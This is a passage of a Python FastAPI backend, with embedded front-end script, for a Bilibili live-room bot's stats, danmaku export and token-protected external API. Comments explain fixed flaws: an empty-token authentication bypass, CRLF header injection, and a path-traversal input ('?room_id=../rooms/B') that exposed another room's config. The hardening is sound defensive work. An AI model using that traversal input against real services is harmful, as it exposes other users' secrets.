        import io as _io

        _hbuf = _io.StringIO()
        _csv.writer(_hbuf).writerow(["时间", "用户", "UID", "内容"])
        parts = ["\ufeff", _hbuf.getvalue()]
        offset = 0
        exported = 0
        while exported < _DANMAKU_EXPORT_MAX_ROWS:
            page = await asyncio.to_thread(
                _danmaku_fetch_page, db_path, date_from, date_to, bool(asc), ranges,
                offset, _DANMAKU_EXPORT_CHUNK)
            if not page:
                break
            parts.append(await asyncio.to_thread(_danmaku_csv_block, page, tz))
            await asyncio.sleep(0)          # 让出事件循环（关键）
            offset += len(page)
            exported += len(page)
            if len(page) < _DANMAKU_EXPORT_CHUNK:
                break
        text = "".join(parts)
        fname = f"danmaku_{_safe_filename_part(room_id)}"
        if ranges:
            # **HTTP 头只能放 ISO-8859-1**：这里绝对不能用中文（如「2段选中日期」），
            # 否则 starlette 在拼 Content-Disposition 时抛
            # `'latin-1' codec can't encode characters`，整个导出 500。
            # 用「首日_末日_段数」这种纯 ASCII 形式，信息量一样。
            #
            # **`dates` 的原文是用户输入的**：`_dates_to_ranges` 会把非法日期
            # 静默跳过（`ranges` 里只剩合法的），而这里以前取 `sel[-1]` 的
            # **原文**拼进响应头 —— 只要有一个合法日期混着一个恶意串，
            # 就是一个 header 注入（Starlette 不校验 CRLF）。
            # 一律过 `_safe_filename_part`：只留 `[0-9A-Za-z._-]`。
            sel = [x.strip() for x in str(dates or "").split(",") if x.strip()]
            head = _safe_filename_part(sel[0]) if sel else ""
            tail = _safe_filename_part(sel[-1]) if sel else ""
            fname += f"_{head}_{tail}_{len(ranges)}seg"
        elif date_from or date_to:
            fname += (f"_{_safe_filename_part(date_from)}"
                      f"_{_safe_filename_part(date_to)}")
        fname += ".csv"
        return Response(
            content=text,
            media_type="text/csv",
            headers={"Content-Disposition": f'attachment; filename="{fname}"'},
        )
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s danmaku export failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc)


@app.delete("/api/rooms/{room_id}/danmaku/clear")
async def api_room_danmaku_clear_dates(room_id: str, date_from: str = "", date_to: str = "",
                                       dates: str = ""):
    """按日期删除弹幕记录（`dates=` 支持多选的非连续日期）。

    不传任何日期参数 = 清空该房间**全部**弹幕（前端有二次确认，属既有功能）。
    """
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"deleted": 0}
    try:
        return await asyncio.to_thread(
            _danmaku_clear_blocking, db_path, date_from, date_to,
            _parse_dates_param(dates, _room_tz(room_id)))
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s danmaku clear failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc)




# ══════════════════════════════════════════════════════════════
#  外部 API — 供 AstrBot 插件等第三方查询（Token 认证）
# ══════════════════════════════════════════════════════════════


def _verify_api_token(request: Request) -> bool:
    """验证外部 API Token（支持全局和按房间两种模式）。"""
    token = request.query_params.get("token", "") or request.headers.get("Authorization", "").replace("Bearer ", "")
    token = str(token or "").strip()

    # **空 token 一律拒绝**。这一条曾经没有，后果是实打实的鉴权绕过：
    # 房间配置里 `api_enabled: true` 但 `api_token` 是空（用户手改 config.yaml、
    # 或者从旧版本带过来的配置），下面的比较就退化成 `"" == ""` → 任何人
    # 只要知道直播间号（公开信息）就能 `GET /api/external/ranking?room_id=X`
    # 读到该房间的完整统计与盈亏。实测过：不带 token 也返回 200。
    # 同理，`?token=` 这种显式空值也必须挡在门外。
    if not token:
        return False

    # 1. 先检查全局 token（常量时间比较，避免逐字节时序侧信道）
    if _API_TOKEN and secrets.compare_digest(str(_API_TOKEN), token):
        return True

    # 2. 如果传了 room_id，检查该房间的 token
    room_id = request.query_params.get("room_id", "")
    if room_id:
        # room_id 会被拼成文件路径（rooms/<id>/config.yaml），而且它来自
        # **查询参数**，路径中间件的 `_m_room` 完全看不到。不校验的话
        # `?room_id=../rooms/B` 会让 token 检查去读 B 的配置（实测能通过）。
        if not _valid_ident(room_id):
            return False
        raw = _load_room_raw_config(room_id)
        web_ui = _cfg_dict(raw.get("web_ui"))
        expected = str(web_ui.get("api_token") or "")
        # expected 必须非空：否则「开启了 API 但没设密钥」= 人人可读
        if web_ui.get("api_enabled") and expected and secrets.compare_digest(expected, token):
            return True

    return False


@app.get("/api/external/user_stats")
async def api_external_user_stats(
    request: Request,
    room_id: str = "",
    uid: int = 0,
    period: str = "all",
):
    """
    外部查询接口：获取用户指定时间范围的礼物/盲盒统计。
    
    Args:
        room_id: 房间号（多房间模式必填）
        uid: B站 UID
        period: 时间范围 today|week|month|all
    
    需要 Token 认证：?token=xxx 或 Authorization: Bearer xxx
    """
    if not _verify_api_token(request):
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
    # room_id 直接进 `_room_db_path()` 拼路径。`_verify_api_token` 里已经拒了
    # 非法标识符，这里再显式给一个 400 —— 免得以后有人改了 token 校验
    # 就把路径穿越的口子重新打开（这条参数**不在**路径里，中间件看不见）。
    if room_id and not _valid_ident(room_id):
        return JSONResponse({"error": "房间号不合法"}, status_code=400)

    if not uid:
        return JSONResponse({"error": "请提供 uid"}, status_code=400)

    # 确定数据库路径
    if room_id:
        db_path = _room_db_path(room_id)
    else:
        db_path = Path(_DB_PATH)

    if not db_path.exists():
        return JSONResponse({"error": "房间数据不存在"}, status_code=404)
    try:
        # 查询 + 拼结果整段放线程：同步跑会冻住事件循环（见函数注释）
        return await asyncio.to_thread(_external_user_stats_blocking, db_path, uid, period)
    except Exception as exc:
        logger.exception("external user_stats failed")
        return _error_response(exc)


@app.get("/api/external/api_token")
async def api_external_get_token(request: Request):
    """获取当前 API Key 配置状态和接口地址。"""
    global _API_DOMAIN

    # 优先使用配置的域名，否则自动检测
    if _API_DOMAIN:
        base = _API_DOMAIN.rstrip("/")
    else:
        host = request.headers.get("host", f"{_HTTP_HOST}:{_HTTP_PORT}")
        scheme = request.headers.get("x-forwarded-proto", "http")
        base = f"{scheme}://{host}"
    api_url = f"{base}/api/external/user_stats"

    if _API_TOKEN:
        masked = _API_TOKEN[:4] + "*" * min(len(_API_TOKEN) - 4, 8) + _API_TOKEN[-2:] if len(_API_TOKEN) > 8 else "****"
    else:
        masked = ""
    return {
        "ok": True,
        "has_key": bool(_API_TOKEN),
        "key_masked": masked,
        "api_url": api_url,
        "api_domain": _API_DOMAIN,
    }


def _external_user_stats_blocking(db_path: Path, uid, period) -> dict:
    """api_external_user_stats 的同步实现（**必须**在线程里跑）。

    20 万行实测 6.7s / 1.3s，同步跑会把整个事件循环冻住 ——
    exe 模式下所有房间的机器人会跟着一起哑掉。
    """
    # 用配置时区算「今天/本周/本月」，否则和 month 列（配置时区写入）口径不一致
    start_ts, end_ts = tzutil.period_range(period)

    conn = _connect(db_path)
    try:
        conn.row_factory = sqlite3.Row

        # 通用礼物统计（含盲盒）- 普通礼物的价值从 raw_json.total_coin 提取
        gift_rows = conn.execute(
            """
            SELECT
                COUNT(1) as total_events,
                COALESCE(SUM(gift_num), 0) as total_gift_count,
                COALESCE(SUM(CASE WHEN is_blind_box=0 THEN CAST(CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.total_coin') END AS INTEGER) / 100 ELSE actual_value END), 0) as total_value
            FROM gift_events
            WHERE uid = ? AND ts >= ? AND ts <= ? AND event_type = 'SEND_GIFT'
            """,
            (uid, start_ts, end_ts),
        ).fetchone()

        # 盲盒统计
        blind_rows = conn.execute(
            """
            SELECT
                COALESCE(SUM(gift_num), 0) as blind_count,
                COALESCE(SUM(blind_box_cost), 0) as blind_cost,
                COALESCE(SUM(actual_value), 0) as blind_actual,
                COALESCE(SUM(profit_value), 0) as blind_profit
            FROM gift_events
            WHERE uid = ? AND ts >= ? AND ts <= ? AND is_blind_box = 1
              AND event_type = 'SEND_GIFT'
            """,
            (uid, start_ts, end_ts),
        ).fetchone()

        # 按礼物名称分组统计（普通礼物从 raw_json 提取 total_coin 作为价值，gift_info.img_basic 作为图标）
        gift_detail_rows = conn.execute(
            """
            SELECT g.gift_name,
                   COALESCE(SUM(g.gift_num), 0) as total_num,
                   COALESCE(SUM(CAST(CASE WHEN json_valid(g.raw_json) THEN json_extract(g.raw_json, '$.total_coin') END AS INTEGER)), 0) / 100 as total_value,
                   COALESCE(
                       (SELECT CASE WHEN json_valid(sub.raw_json) THEN json_extract(sub.raw_json, '$.gift_info.img_basic') END
                        FROM gift_events sub
                        WHERE sub.uid = g.uid AND sub.gift_name = g.gift_name
                          AND sub.is_blind_box = 0 AND sub.ts >= ? AND sub.ts <= ?
                          AND CASE WHEN json_valid(sub.raw_json) THEN json_extract(sub.raw_json, '$.gift_info.img_basic') END IS NOT NULL
                          AND CASE WHEN json_valid(sub.raw_json) THEN json_extract(sub.raw_json, '$.gift_info.img_basic') END != ''
                        ORDER BY sub.ts DESC LIMIT 1),
                   ''
                   ) as gift_icon
            FROM gift_events g
            WHERE g.uid = ? AND g.ts >= ? AND g.ts <= ? AND g.is_blind_box = 0
              AND g.event_type = 'SEND_GIFT'
            GROUP BY g.gift_name
            ORDER BY total_num DESC
            """,
            (start_ts, end_ts, uid, start_ts, end_ts),
        ).fetchall()

        # 盲盒明细（从 raw_json 提取盲盒名称）
        blind_detail_rows = conn.execute(
            """
            SELECT
                CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.blind_gift.original_gift_name') END as box_name,
                CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.blind_gift.gift_name') END as box_gift_name,
                gift_name as item_name,
                COALESCE(SUM(gift_num), 0) as total_num,
                COALESCE(SUM(blind_box_cost), 0) as total_cost,
                COALESCE(SUM(profit_value), 0) as total_profit,
                COALESCE(
                    (SELECT CASE WHEN json_valid(sub2.raw_json) THEN json_extract(sub2.raw_json, '$.gift_info.img_basic') END
                     FROM gift_events sub2
                     WHERE sub2.uid = g.uid AND sub2.gift_name = g.gift_name
                       AND sub2.is_blind_box = 1 AND sub2.ts >= ? AND sub2.ts <= ?
                       AND CASE WHEN json_valid(sub2.raw_json) THEN json_extract(sub2.raw_json, '$.gift_info.img_basic') END IS NOT NULL
                       AND CASE WHEN json_valid(sub2.raw_json) THEN json_extract(sub2.raw_json, '$.gift_info.img_basic') END != ''
                     ORDER BY sub2.ts DESC LIMIT 1),
                    ''
                ) as item_icon
            FROM gift_events g
            WHERE g.uid = ? AND g.ts >= ? AND g.ts <= ? AND g.is_blind_box = 1
              AND g.event_type = 'SEND_GIFT'
            GROUP BY box_name, item_name
            ORDER BY box_name, total_num DESC
            """,
            (start_ts, end_ts, uid, start_ts, end_ts),
        ).fetchall()

        # 弹幕数统计
        danmaku_count = 0
        try:
            dm_row = conn.execute(
                "SELECT COUNT(*) as cnt FROM danmaku_log WHERE uid = ? AND ts >= ? AND ts <= ?",
                (uid, start_ts, end_ts),
            ).fetchone()
            if dm_row:
                danmaku_count = int(dm_row["cnt"])
        except Exception:
            pass  # danmaku_log 表可能不存在

        # 获取用户信息（uname + avatar + guard_level）
        user_row = conn.execute(
            """
            SELECT uname,
                   COALESCE(
                       CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.base.face') END,
                       CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.face') END,
                       ''
                   ) as avatar,
                   COALESCE(
                       CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.guard.level') END,
                       CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.medal.guard_level') END,
                       0
                   ) as guard_level
            FROM gift_events WHERE uid = ? AND raw_json IS NOT NULL AND raw_json != ''
              AND event_type = 'SEND_GIFT'
            ORDER BY
                CASE
                    WHEN CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.guard.level') END IS NOT NULL AND CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.guard.level') END > 0 THEN 0
                    WHEN CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.medal.guard_level') END IS NOT NULL AND CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.sender_uinfo.medal.guard_level') END > 0 THEN 1
                    ELSE 2
                END,
                ts DESC
            LIMIT 1
            """,
            (uid,),
        ).fetchone()

        conn.close()

        uname = user_row["uname"] if user_row else f"UID:{uid}"
        avatar = user_row["avatar"] if user_row and user_row["avatar"] else ""
        guard_level = int(user_row["guard_level"]) if user_row and user_row["guard_level"] else 0

        # DB 存储单位是 电池（金瓜子÷100），直接使用
        def _to_battery(v: int) -> int:
            return int(v)

        # 构建礼物名称明细
        gift_details = []
        for r in gift_detail_rows:
            gift_details.append({
                "name": r["gift_name"],
                "count": int(r["total_num"]),
                "value": _to_battery(r["total_value"]),
                "icon": r["gift_icon"] or "",
            })

        blind_details = []
        box_groups: dict[str, dict] = {}
        for r in blind_detail_rows:
            box_name = r["box_name"] or "未知盲盒"
            if box_name not in box_groups:
                box_groups[box_name] = {"items": [], "total_count": 0, "total_cost": 0, "total_profit": 0}
            g = box_groups[box_name]
            g["items"].append({
                "name": r["item_name"],
                "count": int(r["total_num"]),
                "cost": _to_battery(r["total_cost"]),
                "profit": _to_battery(r["total_profit"]),
                "icon": r["item_icon"] or "",
            })
            g["total_count"] += int(r["total_num"])
            g["total_cost"] += int(r["total_cost"])
            g["total_profit"] += int(r["total_profit"])
        for box_name, g in box_groups.items():
            blind_details.append({
                "box_name": box_name,
                "count": g["total_count"],
                "cost": g["total_cost"],
                "profit": g["total_profit"],
                "items": g["items"],
            })

        return {
            "ok": True,
            "uid": uid,
            "uname": uname,
            "avatar": avatar,
            "guard_level": guard_level,
            "period": period,
            "danmaku_count": danmaku_count,
            "gift": {
                "total_events": int(gift_rows["total_events"]),
                "total_gift_count": int(gift_rows["total_gift_count"]),
                "total_value": _to_battery(gift_rows["total_value"]),
                "details": gift_details,
            },
            "blindbox": {
                "count": int(blind_rows["blind_count"]),
                "cost": _to_battery(blind_rows["blind_cost"]),
                "actual": _to_battery(blind_rows["blind_actual"]),
                "profit": _to_battery(blind_rows["blind_profit"]),
                "details": blind_details,
            },
        }


    finally:
        # 查询中途抛异常也要关连接：Windows 上被 sqlite 打开的库文件
        # **不允许删除/替换**；overlay 这类高频轮询接口一旦持续报错，
        # 泄漏的句柄会把进程的文件句柄耗光。
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass


@app.post("/api/external/api_token")
async def api_external_generate_key(request: Request):
    """随机生成一个强 API Key 并保存到配置文件。"""
    global _API_TOKEN
    import secrets as _secrets

    # 生成 32 字节随机 hex 密钥（64 位强随机串）
    new_key = _secrets.token_hex(32)

    # 更新内存
    _API_TOKEN = new_key

    # 保存到 config.yaml
    try:
        cfg_path = Path(_CONFIG_YAML_PATH)
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        web_ui = _ensure_web_ui(raw)
        web_ui["api_token"] = new_key
        atomic_write_text(
            cfg_path,
            yaml.dump(raw, default_flow_style=False, allow_unicode=True),
            backup=True,
        )
        logger.info("api_token saved to %s", cfg_path)
    except Exception as exc:
        logger.warning("failed to save api_token: %s", exc)
        return JSONResponse({"error": f"保存失败: {exc}"}, status_code=500)

    masked = new_key[:6] + "*" * (len(new_key) - 10) + new_key[-4:] if len(new_key) > 12 else "****"
    return {
        "ok": True,
        "message": "新 API Key 已生成并生效",
        "key_masked": masked,
        "full_key": new_key,
    }


@app.post("/api/external/clear_key")
async def api_external_clear_key():
    """清空**全局** API Key（房间级密钥要各自单独关）。

    以前返回的是「API Key 已清空，外部查询已禁用」—— 这句话是假的：
    房间可以在「房间 → API」里各自开启外部查询，那里的 token 与全局 key
    无关，这里一个字节都没动。用户以为已经关死了，实际上别人拿着房间 token
    照样能读。现在如实回答：还开着几个房间、要不要去关。
    """
    global _API_TOKEN

    _API_TOKEN = ""
    try:
        cfg_path = Path(_CONFIG_YAML_PATH)
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        web_ui = _ensure_web_ui(raw)
        web_ui["api_token"] = ""
        atomic_write_text(
            cfg_path,
            yaml.dump(raw, default_flow_style=False, allow_unicode=True),
            backup=True,
        )
        logger.info("api_token cleared")
    except Exception as exc:  # noqa: BLE001
        logger.warning("failed to clear api_token: %s", exc)
        return JSONResponse({"error": f"清空失败: {exc}"}, status_code=500)

    # 数一下还有哪些房间开着外部查询（它们的密钥是独立的）
    still_on: list[str] = []
    for room in _list_rooms_from_disk():
        rid = str(room.get("room_id") or "")
        if not rid:
            continue
        raw = _load_room_raw_config(rid)
        wui = _cfg_dict(raw.get("web_ui"))
        if wui.get("api_enabled") and str(wui.get("api_token") or ""):
            still_on.append(rid)

    if still_on:
        msg = (f"全局 Key 已清空，但还有 {len(still_on)} 个房间单独开着外部查询"
               f"（{'、'.join(still_on[:5])}）—— 要彻底关闭请到各房间的「API」里逐个关掉")
    else:
        msg = "全局 Key 已清空，且没有任何房间单独开启外部查询"
    return {"ok": True, "message": msg, "rooms_with_api": still_on}


def _external_ranking_blocking(db_path: Path, period, gift_type, limit) -> dict:
    """api_external_ranking 的同步实现（**必须**在线程里跑）。

    20 万行实测 6.7s / 1.3s，同步跑会把整个事件循环冻住 ——
    exe 模式下所有房间的机器人会跟着一起哑掉。
    """
    # 用配置时区算「今天/本周/本月」，与 month 列（配置时区写入）保持同一口径
    start_ts, end_ts = tzutil.period_range(period)

    limit = min(max(limit, 1), 100)

    conn = _connect(db_path)
    try:
        cur = conn.cursor()

        where = "ts >= ? AND ts <= ? AND event_type = 'SEND_GIFT'"
        params: list = [start_ts, end_ts]
        if gift_type == "gift":
            where += " AND is_blind_box = 0"
        elif gift_type == "blindbox":
            where += " AND is_blind_box = 1"

        cur.execute(f"""
            SELECT uid, uname,
                   COUNT(1) as event_count,
                   COALESCE(SUM(gift_num), 0) as total_count,
                   COALESCE(SUM(
                       CASE WHEN is_blind_box = 0
                            THEN CAST(CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.total_coin') END AS INTEGER) / 100
                            ELSE actual_value
                       END), 0) as total_value,
                   COALESCE(SUM(profit_value), 0) as total_profit
            FROM gift_events
            WHERE {where}
            GROUP BY uid
            -- 并列必须有确定性顺序：这个接口是给 overlay 高频轮询的，
            -- 顺序抖动会让观众看到自己的名次一会儿上一会儿下。
            ORDER BY total_value DESC, total_count DESC, uid ASC
            LIMIT ?
        """, params + [limit])
        rows = cur.fetchall()
        conn.close()

        ranking = []
        for r in rows:
            battery = int(r[4])
            profit_battery = int(r[5])
            ranking.append({
                "uid": int(r[0]),
                "uname": str(r[1]),
                # `count` 历史上是**件数**（SUM(gift_num)），和 /api/rooms/{id}/ranking
                # 的「条数」不是一回事。老字段含义保持不变（第三方 overlay 在用），
                # 另给 event_count（条）和 gift_count（件，= count）把口径写清楚。
                "count": int(r[3]),          # 件数（SUM(gift_num)）—— 老字段，含义不变
                "event_count": int(r[2]),    # 条数（COUNT(1)）
                "gift_count": int(r[3]),     # 件数，和 count 同值，名字写清楚
                # 单位与 /api/external/user_stats 保持一致：**电池**
                # （金瓜子 ÷100 = 电池；盲盒 actual_value 本身就是电池）。
                # 曾误改成「元」，导致两个外部接口差 10 倍 —— 这是对外契约，不能再动。
                "value": battery,
                "profit": profit_battery,
                # 顺手把元也算好，省得调用方自己除（新增字段，不改变上面两个的含义）
                "value_yuan": round(battery / 10.0, 2),
                "profit_yuan": round(profit_battery / 10.0, 2),
            })
        return {"ok": True, "ranking": ranking, "total": len(ranking)}


    finally:
        # 查询中途抛异常也要关连接：Windows 上被 sqlite 打开的库文件
        # **不允许删除/替换**；overlay 这类高频轮询接口一旦持续报错，
        # 泄漏的句柄会把进程的文件句柄耗光。
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass

@app.get("/api/external/ranking")
async def api_external_ranking(
    request: Request,
    room_id: str = "",
    period: str = "all",
    gift_type: str = "all",
    limit: int = 20,
):
    """
    外部查询接口：获取房间的送礼排行。
    
    Args:
        room_id: 房间号
        period: today|week|month|all
        gift_type: all|gift|blindbox
        limit: 返回条数（默认20，最大100）
    
    需要 Token 认证：?token=xxx
    """
    if not _verify_api_token(request):
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
    if not room_id:
        return JSONResponse({"error": "请提供 room_id"}, status_code=400)
    if not _valid_ident(room_id):
        return JSONResponse({"error": "房间号不合法"}, status_code=400)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return JSONResponse({"error": "房间数据不存在"}, status_code=404)
    try:
        # 查询 + 拼结果整段放线程：同步跑会冻住事件循环（见函数注释）
        return await asyncio.to_thread(_external_ranking_blocking, db_path, period, gift_type, limit)
    except Exception as exc:
        logger.exception("external ranking failed")
        return _error_response(exc)


def _external_room_stats_blocking(db_path: Path, period) -> dict:
    """api_external_room_stats 的同步实现（**必须**在线程里跑）。

    20 万行实测 6.7s / 1.3s，同步跑会把整个事件循环冻住 ——
    exe 模式下所有房间的机器人会跟着一起哑掉。
    """
    # 用配置时区算「今天/本周/本月」，与 month 列（配置时区写入）保持同一口径
    start_ts, end_ts = tzutil.period_range(period)

    conn = _connect(db_path)
    try:
        conn.row_factory = sqlite3.Row

        # 总览
        overview = conn.execute("""
            SELECT
                COUNT(DISTINCT uid) as total_users,
                COUNT(1) as total_events,
                COALESCE(SUM(gift_num), 0) as total_gifts,
                COALESCE(SUM(CASE WHEN is_blind_box=0 THEN CAST(CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.total_coin') END AS INTEGER) / 100 ELSE actual_value END), 0) as total_value,
                COALESCE(SUM(CASE WHEN is_blind_box=1 THEN 1 ELSE 0 END), 0) as blind_users,
                COALESCE(SUM(CASE WHEN is_blind_box=1 THEN gift_num ELSE 0 END), 0) as blind_count,
                COALESCE(SUM(CASE WHEN is_blind_box=1 THEN blind_box_cost ELSE 0 END), 0) as blind_cost,
                COALESCE(SUM(CASE WHEN is_blind_box=1 THEN profit_value ELSE 0 END), 0) as blind_profit
            FROM gift_events
            WHERE ts >= ? AND ts <= ? AND event_type = 'SEND_GIFT'
        """, (start_ts, end_ts)).fetchone()

        conn.close()

        return {
            "ok": True,
            "period": period,
            "overview": {
                "total_users": int(overview["total_users"]),
                "total_events": int(overview["total_events"]),
                "total_gifts": int(overview["total_gifts"]),
                "total_value": int(overview["total_value"]),
                "blind_users": int(overview["blind_users"]),
                "blind_count": int(overview["blind_count"]),
                "blind_cost": int(overview["blind_cost"]),
                "blind_profit": int(overview["blind_profit"]),
            },
        }


    finally:
        # 查询中途抛异常也要关连接：Windows 上被 sqlite 打开的库文件
        # **不允许删除/替换**；overlay 这类高频轮询接口一旦持续报错，
        # 泄漏的句柄会把进程的文件句柄耗光。
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass

@app.get("/api/external/room_stats")
async def api_external_room_stats(
    request: Request,
    room_id: str = "",
    period: str = "all",
):
    """
    外部查询接口：获取房间整体统计数据。
    
    Args:
        room_id: 房间号
        period: today|week|month|all
    
    需要 Token 认证：?token=xxx
    """
    if not _verify_api_token(request):
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
    if not room_id:
        return JSONResponse({"error": "请提供 room_id"}, status_code=400)
    if not _valid_ident(room_id):
        return JSONResponse({"error": "房间号不合法"}, status_code=400)

    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return JSONResponse({"error": "房间数据不存在"}, status_code=404)
    try:
        # 查询 + 拼结果整段放线程：同步跑会冻住事件循环（见函数注释）
        return await asyncio.to_thread(_external_room_stats_blocking, db_path, period)
    except Exception as exc:
        logger.exception("external room_stats failed")
        return _error_response(exc)


@app.post("/api/external/api_domain")
async def api_external_save_domain(request: Request):
    """保存 API 外部域名到配置文件并更新内存。"""
    global _API_DOMAIN
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    domain = str(body.get("domain", "")).strip().rstrip("/")
    _API_DOMAIN = domain

    try:
        cfg_path = Path(_CONFIG_YAML_PATH)
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        web_ui = _ensure_web_ui(raw)
        web_ui["api_domain"] = domain
        atomic_write_text(
            cfg_path,
            yaml.dump(raw, default_flow_style=False, allow_unicode=True),
            backup=True,
        )
        logger.info("api_domain saved: %s", domain or "(empty, auto-detect)")
    except Exception as exc:
        logger.warning("failed to save api_domain: %s", exc)
        return JSONResponse({"error": f"保存失败: {exc}"}, status_code=500)

    return {"ok": True, "message": "外部域名已保存，即时生效", "api_domain": domain}


@app.post("/api/external/restart")
async def api_external_restart():
    """重启 WebUI 服务（让配置完全生效）。"""
    import sys as _sys
    import os as _os
    logger.info("WebUI restart requested via external API config")

    # 异步启动重启：先返回响应，再退出进程（由启动脚本自动重启）
    async def _delayed_restart():
        await asyncio.sleep(1)
        _os.execl(_sys.executable, _sys.executable, *[_sys.argv[0]])

    asyncio.create_task(_delayed_restart())
    return {"ok": True, "message": "正在重启 WebUI..."}


# ══════════════════════════════════════════════════════════════
#  HTML
# ══════════════════════════════════════════════════════════════════

INDEX_HTML = r"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Ayabot 直播间机器人</title>
<link rel="icon" href="/favicon.ico" sizes="any">
<link rel="icon" type="image/png" sizes="192x192" href="/icon-192.png">
<link rel="apple-touch-icon" href="/icon-192.png">
<meta name="theme-color" content="#2563eb">
<script src="/vendor/tailwind.js?v=__AYABOT_VERSION__"></script>
<script src="/vendor/vue.global.prod.js?v=__AYABOT_VERSION__"></script>
<script src="/vendor/chart.umd.min.js?v=__AYABOT_VERSION__"></script>
<script src="/vendor/modern-screenshot.js?v=__AYABOT_VERSION__"></script>
<script>
/* ── 前端库兜底 ──
   四个库都内置在 app/web/vendor/ 里随程序发布，正常情况下永远走本地，不依赖任何外网 CDN。
   （以前从 unpkg / jsdelivr 拉，国内一旦连不上 Vue 就不会挂载，用户看到的是整页 {{ }} 裸模板。）
   下面这段只在极端情况下（内置文件缺失 / 被安全软件拦截）才去试一次 CDN。 */
(function () {
    var need = [];
    if (typeof Vue === 'undefined') need.push(['https://unpkg.com/vue@3/dist/vue.global.prod.js', 'Vue']);
    if (typeof Chart === 'undefined') need.push(['https://cdn.jsdelivr.net/npm/chart.js@4', 'Chart']);
    if (need.length) {
        for (var i = 0; i < need.length; i++) {
            try { document.write('<script src="' + need[i][0] + '"><\/script>'); } catch (e) {}
        }
    }
})();
</script>
<script>
/* ── 机器人配置模板的打包 / 套用 ──
   机器人配置模板要带的是「机器人配置」这一整页：features（功能模板）+ keyword_reply（关键词回复）
   + custom_fortunes（自定义签文）+ cooldown / rate_limit（冷却与限流）。
   以前只存 roomCfg.features，同级的签文和关键词规则会被静默丢掉（issue #3），
   于是「从房间 A 存模板 → 套到房间 B」之后 #抽签 还是默认签文、关键词规则也是空的。

   老模板的 config 就是扁平的 features 本身，没有 __ayabot_bot_tpl 标记，靠它区分新旧。 */
(function (root) {
    var MARK = '__ayabot_bot_tpl';
    var VER = 2;

    function clone(v) { return v == null ? v : JSON.parse(JSON.stringify(v)); }
    function isObj(v) { return !!v && typeof v === 'object' && !Array.isArray(v); }
    function hasContent(o) { return isObj(o) && Object.keys(o).length > 0; }
    function own(o, k) { return Object.prototype.hasOwnProperty.call(o, k); }

    // 签文：丢掉空串 / 空数组，别把界面上的占位值当成真实签文搬过去
    function pruneFortunes(src) {
        if (!isObj(src)) return null;
        var out = {}, k, v, arr;
        for (k in src) {
            if (!own(src, k)) continue;
            v = src[k];
            if (Array.isArray(v)) {
                arr = v.filter(function (t) { return t != null && String(t).trim() !== ''; });
                if (arr.length) out[k] = arr;
            } else if (typeof v === 'string' && v.trim() !== '') {
                out[k] = v;
            }
        }
        return hasContent(out) ? out : null;
    }

    // 关键词规则：统一成后端格式（keywords / allowed_uids 数组），丢掉界面专用的 xxxStr
    function normaliseKeywordReply(src) {
        if (!isObj(src)) return null;
        var rules = Array.isArray(src.rules) ? src.rules : [], outRules = [], i, r, kws, uids;
        for (i = 0; i < rules.length; i++) {
            r = rules[i] || {};
            kws = Array.isArray(r.keywords)
                ? r.keywords
                : String(r.keywordsStr || '').split(/[,，]\s*/);
            kws = kws.map(function (s) { return String(s).trim(); }).filter(Boolean);
            if (!kws.length) continue;
            uids = Array.isArray(r.allowed_uids)
                ? r.allowed_uids
                : String(r.allowedUidsStr || '').split(/[,，]\s*/).map(function (s) { return Number(String(s).trim()); });
            uids = uids.filter(function (n) { return typeof n === 'number' && isFinite(n) && n > 0; });
            outRules.push({
                keywords: kws,
                reply: r.reply || '',
                match_mode: r.match_mode || 'contains',
                allowed_uids: uids.length ? uids : null,
            });
        }
        if (!outRules.length) return null;
        return { enabled: !!src.enabled, cooldown: (src.cooldown == null ? 30 : src.cooldown), rules: outRules };
    }

    // 房间配置 -> 模板 payload
    function pack(roomCfg) {
        var cfg = roomCfg || {};
        var features = clone(cfg.features) || {};
        var kr = cfg.keyword_reply;
        if (!kr && features.keyword_reply) {  // 极老配置把关键词规则塞在 features 里
            kr = features.keyword_reply;
            delete features.keyword_reply;
        }
        var out = {};
        out[MARK] = VER;
        out.features = features;
        var nkr = normaliseKeywordReply(kr);
        if (nkr) out.keyword_reply = nkr;
        var cf = pruneFortunes(cfg.custom_fortunes);
        if (cf) out.custom_fortunes = cf;
        if (hasContent(cfg.cooldown)) out.cooldown = clone(cfg.cooldown);
        if (hasContent(cfg.rate_limit)) out.rate_limit = clone(cfg.rate_limit);
        return out;
    }

    // 模板 payload -> 各段落（老模板：整个 config 就是 features）
    function unpack(tplConfig) {
        var c = tplConfig || {};
